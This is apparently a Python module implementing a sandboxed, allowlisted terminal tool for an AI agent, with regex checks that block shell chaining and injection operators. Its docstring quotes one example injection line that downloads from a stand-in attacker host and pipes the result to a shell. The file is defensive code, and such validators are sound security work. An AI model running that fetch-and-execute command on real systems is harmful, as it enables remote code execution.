"""
Terminal tool with secure command validation.

SECURITY: Validates the full command for shell metacharacters to prevent
command injection via techniques like `echo hi; curl evil.com | sh`.
The allowlist now applies to all commands in a pipeline, not just the first token.
"""

import asyncio
import os
import re
import shlex
import time
from pathlib import Path

from app.core.config import settings
from app.runtime.sandbox import sandbox_manager
from app.schemas.tool_manifest import ToolManifest
from app.schemas.tool_result import ToolResult
from app.tools.base import BaseTool
from app.tools.workspace_paths import session_workspace

manifest = ToolManifest(
    name="terminal",
    description=(
        "Run an allowlisted shell command in the project/workspace root "
        "(e.g. python, git, pytest, npm, ls/dir). Do not use for file edits — use write_file/patch. "
        "Shell operators (;, &&, ||, |, $(), ``) are blocked for security."
    ),
    keywords=[
        "terminal",
        "shell",
        "command",
        "bash",
        "cmd",
        "run",
        "execute",
    ],
    permissions=["terminal.execute"],
    parameters={
        "type": "object",
        "properties": {
            "command": {
                "type": "string",
                "description": "Shell command to run (executable must be allowlisted, no shell operators)",
            },
        },
        "required": ["command"],
        "additionalProperties": False,
    },
)

# Shell metacharacters that enable command chaining/injection
# These allow bypassing the allowlist by running arbitrary commands after the first
_DANGEROUS_SHELL_PATTERNS = [
    (r";", "semicolon (;) - command separator"),
    (r"&&", "double ampersand (&&) - command chaining"),
    (r"\|\|", "double pipe (||) - conditional execution"),
    (r"\|(?!\|)", "pipe (|) - command piping"),
    (r"\$\(", "command substitution $()"),
    (r"`", "backtick command substitution"),
    (r"\$\{", "variable expansion ${...}"),
    (r">", "output redirection (>)"),
    (r"<", "input redirection (<)"),
    (r"\n", "newline - command separator"),
    (r"\r", "carriage return"),
]


def _validate_command_security(cmd: str) -> None:
    """
    Validate that a command doesn't contain shell injection vectors.

    Raises:
        PermissionError: If dangerous shell metacharacters are found.
    """
    for pattern, description in _DANGEROUS_SHELL_PATTERNS:
        if re.search(pattern, cmd):
            raise PermissionError(
                f"Command contains disallowed shell operator: {description}. "
                "For complex operations, break them into separate tool calls."
            )


def _split_command(cmd: str, *, windows: bool) -> list[str]:
    """
    Split into argv, removing quotes. On Windows, backslashes are path
    separators rather than escape characters.
    """
    lexer = shlex.shlex(cmd, posix=True)
    lexer.whitespace_split = True
    lexer.commenters = ""
    if windows:
        lexer.escape = ""
    try:
        return list(lexer)
    except ValueError as exc:
        raise ValueError(f"Invalid command syntax: {exc}") from exc


def _executable_name(executable: str) -> str:
    """/usr/bin/python and C:\\Python311\\python.exe both become 'python'."""
    return executable.lower().replace("\\", "/").split("/")[-1].removesuffix(".exe")


def _extract_executable(cmd: str) -> str:
    parts = _split_command(cmd, windows=True)
    if not parts:
        raise ValueError("Command must not be empty.")
    return _executable_name(parts[0])


class TerminalTool(BaseTool):
    manifest = manifest

    async def execute(self, command: str) -> ToolResult:
        start = time.perf_counter()
        workdir: Path | None = None
        cmd = (command or "").strip()

        try:
            if not cmd:
                raise ValueError("Command must not be empty.")

            # SECURITY: Check for shell injection patterns BEFORE checking allowlist
            _validate_command_security(cmd)

            backend = "local"
            if settings.SANDBOX_FOR_TERMINAL:
                backend = await asyncio.to_thread(sandbox_manager.resolve_backend)
            # argv is executed directly (no shell), and the allowlist is checked
            # against exactly what will run.
            argv = _split_command(cmd, windows=os.name == "nt" and backend == "local")
            if not argv:
                raise ValueError("Command must not be empty.")
            executable_name = _executable_name(argv[0])

            if executable_name not in settings.terminal_allowlist:
                raise PermissionError(
                    f"Command '{executable_name}' is not allowlisted. "
                    f"Allowed: {', '.join(sorted(settings.terminal_allowlist))}"
                )

            sandbox_manager.require_isolation(backend)
            workdir = session_workspace()
            sandbox = await sandbox_manager.execute(
                argv,
                workdir=workdir,
                timeout=settings.TERMINAL_TIMEOUT_SECONDS,
                backend=backend,
            )
            stdout = (sandbox.stdout or "").strip()
            stderr = (sandbox.stderr or "").strip()
            metadata = {
                "command": cmd,
                "executable": executable_name,
                "workdir": str(workdir),
                "returncode": sandbox.exit_code,
                "sandbox_id": sandbox.sandbox_id,
                "sandbox": sandbox.metadata,
            }
            if sandbox.success:
                return ToolResult(
                    success=True,
                    output=stdout or None,
                    execution_time=time.perf_counter() - start,
                    metadata=metadata,
                )
            return ToolResult(
                success=False,
                output=stdout or None,
                error=stderr or stdout or f"Exit code {sandbox.exit_code}",
                execution_time=time.perf_counter() - start,
                metadata={**metadata, "stderr": stderr or None},
            )

        except Exception as exc:  # noqa: BLE001
            message = str(exc).strip() or f"{type(exc).__name__}: command failed"
            return ToolResult(
                success=False,
                error=message,
                execution_time=time.perf_counter() - start,
                metadata={
                    "command": cmd or None,
                    "workdir": str(workdir) if workdir else None,
                    "exception": type(exc).__name__,
                },
            )
